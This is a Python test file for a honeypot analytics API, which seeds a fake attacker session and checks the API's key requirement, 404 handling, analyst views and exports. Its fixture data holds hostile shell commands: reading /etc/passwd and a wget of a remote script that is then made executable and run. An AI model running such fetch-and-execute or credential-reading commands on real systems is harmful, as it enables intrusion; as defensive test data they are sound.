"""Every /api/v1 route, taken from the API's own OpenAPI spec so a route added
later is covered without editing this file: it needs the key, it answers on a
database holding a real-looking attack, and an unknown id is a clean 404."""
import re

import pytest

from tests.api.test_live import KEY, client  # noqa: F401  (fixture)

ATTACKER = "203.0.113.50"          # TEST-NET-3: public-looking, never routable
SESSION = "20261229_101500_ab12"
COMMANDS = [
    ("uname -a", "Linux dgx 5.15.0 x86_64 GNU/Linux", "T1082", "System Information Discovery", "discovery"),
    ("cat /etc/passwd", "root:x:0:0:root:/root:/bin/bash", "T1003", "OS Credential Dumping", "credential-access"),
    ("wget http://198.51.100.9/x.sh -O /tmp/x.sh", "saved", "T1105", "Ingress Tool Transfer", "command-and-control"),
    ("chmod +x /tmp/x.sh && /tmp/x.sh", "", "T1059", "Command and Scripting Interpreter", "execution"),
]


@pytest.fixture
def attacked(client):  # noqa: F811
    from core import storage
    from hydrasentinel import data
    storage.init_db()
    for user, pw, event in (("root", "123456", "login_failed"), ("root", "admin", "login_success")):
        storage.insert_auth({"timestamp": "2026-12-29 10:14:59", "src_ip": ATTACKER, "src_port": 40022,
                             "username": user, "password": pw, "auth_type": "password", "event": event})
    for i, (cmd, out, tid, tech, tactic) in enumerate(COMMANDS):
        storage.insert_command({"session_id": SESSION, "timestamp": f"2026-12-29 10:15:{i:02d}",
                                "src_ip": ATTACKER, "public_ip": ATTACKER, "agent": "cowrie",
                                "cmd": cmd, "response": out, "fi_score": 2, "latency_ms": 12,
                                "technique_id": tid, "technique": tech, "tactic": tactic})
    data.clear_caches()           # another test may have cached an empty capture
    yield client
    data.clear_caches()


def _get_routes(client):  # noqa: F811
    spec = client.app.openapi()["paths"]
    return sorted(p for p, ops in spec.items() if p.startswith("/api/v1") and "get" in ops)


# What a real caller would put in each path parameter, from the seeded attack.
KNOWN = {"session_id": SESSION, "ip": ATTACKER, "technique_id": "T1105",
         "ioc": "url:http://198.51.100.9/x.sh"}


def _fill(path, values):
    return re.sub(r"\{([^}]+)\}", lambda m: values.get(m.group(1), "nope-0000"), path)


# Required query parameters, by name, from the spec (a new required one fails loudly).
REQUIRED = {"sql": "SELECT COUNT(*) FROM sessions"}


def _params(client, path):  # noqa: F811
    op = client.app.openapi()["paths"][path]["get"]
    return {x["name"]: REQUIRED[x["name"]] for x in op.get("parameters", [])
            if x.get("required") and x["in"] == "query"}


def test_every_route_needs_the_key(attacked):
    assert len(_get_routes(attacked)) >= 30      # the spec was read, not an empty list
    for path in _get_routes(attacked):
        r = attacked.get(_fill(path, KNOWN))
        assert r.status_code == 401, f"{path} answered without the key: {r.status_code}"


def _session_only(r):
    """Account routes refuse the API key by design: only a signed-in person."""
    return r.status_code == 403 and "signed-in operator" in r.text


def test_every_route_answers_on_a_real_attack(attacked):
    from tests.api.test_live import _sign_in
    key = {"X-API-Key": KEY}
    for path in _get_routes(attacked):
        url = _fill(path, KNOWN)
        r = attacked.get(url, headers=key, params=_params(attacked, path))
        if _session_only(r):
            _sign_in(attacked)
            r = attacked.get(url, params=_params(attacked, path))
            attacked.cookies.clear()
        if "{" in path and not all(n in KNOWN for n in re.findall(r"\{([^}]+)\}", path)):
            # an id this test cannot know in advance (a detection, a correlation)
            assert r.status_code in (200, 404), f"{url}: {r.status_code} {r.text[:200]}"
        else:
            assert r.status_code == 200, f"{url}: {r.status_code} {r.text[:200]}"


def test_an_unknown_id_is_a_clean_404(attacked):
    key = {"X-API-Key": KEY}
    for path in _get_routes(attacked):
        if "{" not in path:
            continue
        r = attacked.get(_fill(path, {}), headers=key)
        assert r.status_code in (403, 404, 422) if _session_only(r) else r.status_code in (404, 422), f"{path}: {r.status_code} {r.text[:200]}"


def test_the_attack_shows_up_where_an_analyst_looks(attacked):
    key = {"X-API-Key": KEY}
    s = attacked.get(f"/api/v1/sessions/{SESSION}", headers=key)
    body = s.text
    assert "wget http://198.51.100.9/x.sh" in body and ATTACKER in body

    listed = attacked.get("/api/v1/sessions", headers=key).text
    assert SESSION in listed

    src = attacked.get(f"/api/v1/sources/{ATTACKER}", headers=key).text
    assert SESSION in src

    mitre = attacked.get("/api/v1/threats/mitre", headers=key).text
    assert "T1105" in mitre and "T1003" in mitre

    creds = attacked.get("/api/v1/auth/top", headers=key).text
    assert "admin" in creds or "123456" in creds


@pytest.mark.parametrize("fmt", ["ocsf", "json", "cef", "ecs"])
def test_export_carries_the_commands_and_logins(attacked, fmt):
    key = {"X-API-Key": KEY}
    commands = attacked.get("/api/v1/export", params={"class": "process", "format": fmt}, headers=key)
    assert commands.status_code == 200 and "198.51.100.9/x.sh" in commands.text
    logins = attacked.get("/api/v1/export", params={"class": "auth", "format": fmt}, headers=key)
    assert logins.status_code == 200 and ATTACKER in logins.text
    assert attacked.get("/api/v1/export", params={"class": "finding", "format": fmt},
                        headers=key).status_code == 200


def test_export_rejects_an_unknown_class_or_format(attacked):
    key = {"X-API-Key": KEY}
    assert attacked.get("/api/v1/export", params={"class": "nope"}, headers=key).status_code == 422
    assert attacked.get("/api/v1/export", params={"format": "nope"}, headers=key).status_code == 422
